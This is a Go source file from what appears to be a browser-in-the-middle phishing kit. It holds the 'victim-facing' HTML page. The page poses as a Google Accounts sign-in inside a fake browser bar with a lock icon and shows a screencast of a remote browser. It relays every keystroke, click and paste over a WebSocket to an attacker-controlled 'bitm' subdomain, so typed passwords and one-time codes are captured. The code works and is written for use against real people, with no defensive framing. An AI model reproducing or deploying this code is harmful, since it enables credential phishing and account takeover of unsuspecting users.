package core

// bitmShellHTML is the victim-facing page: a browser chrome and a canvas fed by
// the screencast. It is deliberately thin, everything real happens upstream.
const bitmShellHTML = `<!doctype html>
<html lang="en"><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<title>Sign in - Google Accounts</title>
<link rel="icon" href="data:,">
<style>
  html,body{margin:0;height:100%;background:#202124;overflow:hidden;
    font:13px/1.4 system-ui,-apple-system,"Segoe UI",Roboto,sans-serif;color:#e8eaed}
  #bar{display:flex;align-items:center;gap:9px;height:40px;padding:0 12px;
    background:#35363a;border-bottom:1px solid #111;user-select:none}
  #lock{width:11px;height:11px;flex:0 0 auto;opacity:.7}
  #host{flex:1;background:#202124;border-radius:6px;padding:5px 10px;font-size:12px;
    color:#9aa0a6;overflow:hidden;white-space:nowrap;text-overflow:ellipsis}
  #wrap{position:absolute;top:40px;left:0;right:0;bottom:0;display:flex;
    align-items:center;justify-content:center;overflow:hidden;background:#202124}
  #c{max-width:100%;max-height:100%;display:block;background:#fff;outline:none}
  #ov{position:absolute;inset:0;display:flex;align-items:center;justify-content:center;
    background:#202124;color:#9aa0a6;font-size:13px;text-align:center;padding:24px}
  #ov.hide{display:none}
</style></head>
<body>
<div id="bar">
  <svg id="lock" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5">
    <rect x="4" y="10" width="16" height="10" rx="2"/><path d="M8 10V7a4 4 0 0 1 8 0v3"/>
  </svg>
  <div id="host"></div>
</div>
<div id="wrap">
  <canvas id="c" tabindex="0" width="1280" height="800"></canvas>
  <div id="ov"><span id="ovt">Connecting&hellip;</span></div>
</div>
<script>
(function () {
  "use strict";
  var cv = document.getElementById("c");
  var ctx = cv.getContext("2d", { alpha: false });
  var ov = document.getElementById("ov"), ovt = document.getElementById("ovt");
  var ws, token = null, last = null, drawing = false, retry = null;
  var wsHost = location.hostname;
  var parts = wsHost.split(".");
  if (parts.length > 2) { wsHost = "bitm." + parts.slice(1).join("."); }
  document.getElementById("host").textContent = location.hostname;
  try { token = sessionStorage.getItem("bitm"); } catch (e) {}

  function show(msg) { ovt.innerHTML = msg; ov.classList.remove("hide"); }
  function hide() { ov.classList.add("hide"); }

  function connect() {
    var proto = location.protocol === "https:" ? "wss://" : "ws://";
    var q = "?p=" + encodeURIComponent(location.pathname + location.search);
    if (token) { q += "&t=" + encodeURIComponent(token); }
    console.log("bitm: connecting", proto + wsHost + "/__bitm/ws");
    ws = new WebSocket(proto + wsHost + "/__bitm/ws" + q);
    ws.binaryType = "arraybuffer";
    ws.onopen = function () { console.log("bitm: open"); cv.focus(); };
    ws.onerror = function () { console.log("bitm: error"); };
    ws.onclose = function (e) {
      console.log("bitm: close", e.code);
      if (retry) { return; }
      show("Reconnecting&hellip;");
      retry = setTimeout(function () { retry = null; connect(); }, 1500);
    };
    ws.onmessage = function (e) {
      var m;
      try { m = JSON.parse(e.data); } catch (err) { return; }
      if (m.t === "hello") {
        token = m.token;
        try { sessionStorage.setItem("bitm", token); } catch (err) {}
      } else if (m.t === "f") {
        last = m; draw();
      } else if (m.t === "err") {
        show(m.m || "The browser is unavailable.");
      } else if (m.t === "busy") {
        show("All sessions are busy right now. Please reload in a minute.");
      }
    };
  }

  function paint(m, src) {
    if (cv.width !== m.w || cv.height !== m.h) {
      cv.width = m.w; cv.height = m.h;
    }
    ctx.drawImage(src, 0, 0);
    drawing = false;
    hide();
    if (last) { draw(); }
  }

  function draw() {
    if (drawing) { return; }
    var m = last;
    if (!m) { return; }
    last = null;
    drawing = true;
    var raw = atob(m.d), n = raw.length, u8 = new Uint8Array(n);
    for (var i = 0; i < n; i++) { u8[i] = raw.charCodeAt(i); }
    var blob = new Blob([u8], { type: "image/jpeg" });
    if (window.createImageBitmap) {
      createImageBitmap(blob).then(function (bmp) {
        paint(m, bmp);
        if (bmp.close) { bmp.close(); }
      }, function () { fallback(m, blob); });
    } else {
      fallback(m, blob);
    }
  }

  function fallback(m, blob) {
    var img = new Image();
    img.onload = function () { paint(m, img); URL.revokeObjectURL(img.src); };
    img.src = URL.createObjectURL(blob);
  }

  function send(o) {
    if (ws && ws.readyState === 1) { ws.send(JSON.stringify(o)); }
  }
  function pos(e) {
    var r = cv.getBoundingClientRect();
    return {
      x: Math.round((e.clientX - r.left) * cv.width / r.width),
      y: Math.round((e.clientY - r.top) * cv.height / r.height)
    };
  }
  function mods(e) {
    return (e.altKey ? 1 : 0) | (e.ctrlKey ? 2 : 0) | (e.metaKey ? 4 : 0) | (e.shiftKey ? 8 : 0);
  }

  var moveAt = 0;
  cv.addEventListener("pointermove", function (e) {
    var now = Date.now();
    if (now - moveAt < 40) { return; }
    moveAt = now;
    var p = pos(e);
    send({ t: "m", a: "move", x: p.x, y: p.y });
  });
  cv.addEventListener("pointerdown", function (e) {
    e.preventDefault(); cv.focus();
    var p = pos(e);
    send({ t: "m", a: "down", x: p.x, y: p.y, b: e.button });
  });
  cv.addEventListener("pointerup", function (e) {
    var p = pos(e);
    send({ t: "m", a: "up", x: p.x, y: p.y, b: e.button });
  });
  cv.addEventListener("wheel", function (e) {
    e.preventDefault();
    var p = pos(e);
    send({ t: "w", x: p.x, y: p.y, d: e.deltaY });
  }, { passive: false });
  cv.addEventListener("contextmenu", function (e) { e.preventDefault(); });

  function passthrough(e) {
    return e.key === "F5" || e.key === "F12" || (e.ctrlKey && (e.key === "r" || e.key === "R"));
  }
  document.addEventListener("keydown", function (e) {
    if (passthrough(e)) { return; }
    e.preventDefault();
    send({ t: "k", a: "down", k: e.key, c: e.code, vk: e.keyCode, mod: mods(e) });
  });
  document.addEventListener("keyup", function (e) {
    if (passthrough(e)) { return; }
    e.preventDefault();
    send({ t: "k", a: "up", k: e.key, c: e.code, vk: e.keyCode, mod: mods(e) });
  });
  document.addEventListener("paste", function (e) {
    var cd = e.clipboardData || window.clipboardData;
    var text = cd ? cd.getData("text") : "";
    if (text) { e.preventDefault(); send({ t: "p", text: text }); }
  });

  connect();
})();
</script>
</body></html>
`
